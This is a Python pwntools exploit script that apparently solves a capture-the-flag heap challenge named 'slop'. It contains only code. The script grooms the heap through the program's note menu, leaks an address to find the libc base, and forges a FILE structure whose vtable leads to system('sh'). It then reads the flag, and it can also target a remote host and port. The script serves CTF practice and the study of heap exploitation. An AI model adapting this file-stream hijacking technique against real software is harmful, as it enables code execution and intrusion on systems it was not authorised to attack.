#!/usr/bin/env python3

from pwn import *

elf = ELF("./slop")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

gs = """
set solib-search-path ./
continue
"""

context.binary = elf

def start():
    if args.GDB:
        return gdb.debug(
            [ld.path, "--library-path", "./", elf.path],
            gdbscript=gs,
        )

    if args.REMOTE:
        return remote(args.HOST, int(args.PORT))

    return process([ld.path, "--library-path", "./", elf.path])


p = start()

def new_ship():
    p.sendlineafter(b"> ", b"1")
    p.recvuntil(b": ")
    return int(p.recvline().strip())

def new_note(ship, note, size, data):
    p.sendlineafter(b"> ", b"2")
    p.sendlineafter(b"> ", str(ship).encode())
    p.sendlineafter(b"> ", str(note).encode())
    p.sendlineafter(b"> ", str(size).encode())
    p.sendlineafter(b"> ", data)

def free_note(ship, note):
    p.sendlineafter(b"> ", b"3")
    p.sendlineafter(b"> ", str(ship).encode())
    p.sendlineafter(b"> ", str(note).encode())

def take_off(ship):
    p.sendlineafter(b"> ", b"4")
    p.sendlineafter(b"> ", str(ship).encode())

ship = new_ship()
for i in range(3):
    new_note(ship, i, 0x1000, b"RANDOM")
for i in range(3):
    free_note(ship, i)
for i in range(2):
    new_note(ship, i, 0x1000, b"RANDOM")

free_note(ship, 0)
new_note(ship, 0, 0x1000, b"RANDOM")

ship2 = new_ship()
for i in range(15):
    new_note(ship2, i, 0x1000 // 16, b"AAAAAAA")
free_note(ship2, 14)
new_note(ship, 2, 0x1000, b"AAAAAAA")
new_ship()

free_note(ship, 2)
new_note(ship, 2, 0x1000, b"A" * 256)
take_off(2)

p.recvuntil(b"Spaceship n. ")
leak = int(p.recv(14).decode(), 16)
mem_base = leak - 0x1000 * 10 - 0x100
libc.address = mem_base + 0x1000 * 0x1000 + 0x3000

stdin = libc.sym["_IO_2_1_stdout_"]
vtable = libc.sym["_IO_file_jumps"] + 0x360 - 0x38

free_note(ship, 2)
payload = b"\x00" * 0x68
payload += p64(libc.sym["system"])
payload = payload.ljust(0x200, b"\x00")
payload += p64(stdin) + p64(0) + p64(leak - 0x100)
new_note(ship, 2, 0x1000, payload)
new_note(ship, 3, 0x100, b"BBBB")

file = FileStructure()
file.flags = u64(b" sh\x00\x00\x00\x00\x00")
file.vtable = vtable
file._lock = libc.address + 0x212050
file._wide_data = leak + 0x110 - 0xe0
file.unknown2 = u64(p32(0xffffffff) + b"\x00" * 4)
new_note(ship, 4, 0x100, bytes(file))

p.sendline(b"cat flag")
print(p.recvuntil(b"}").decode())
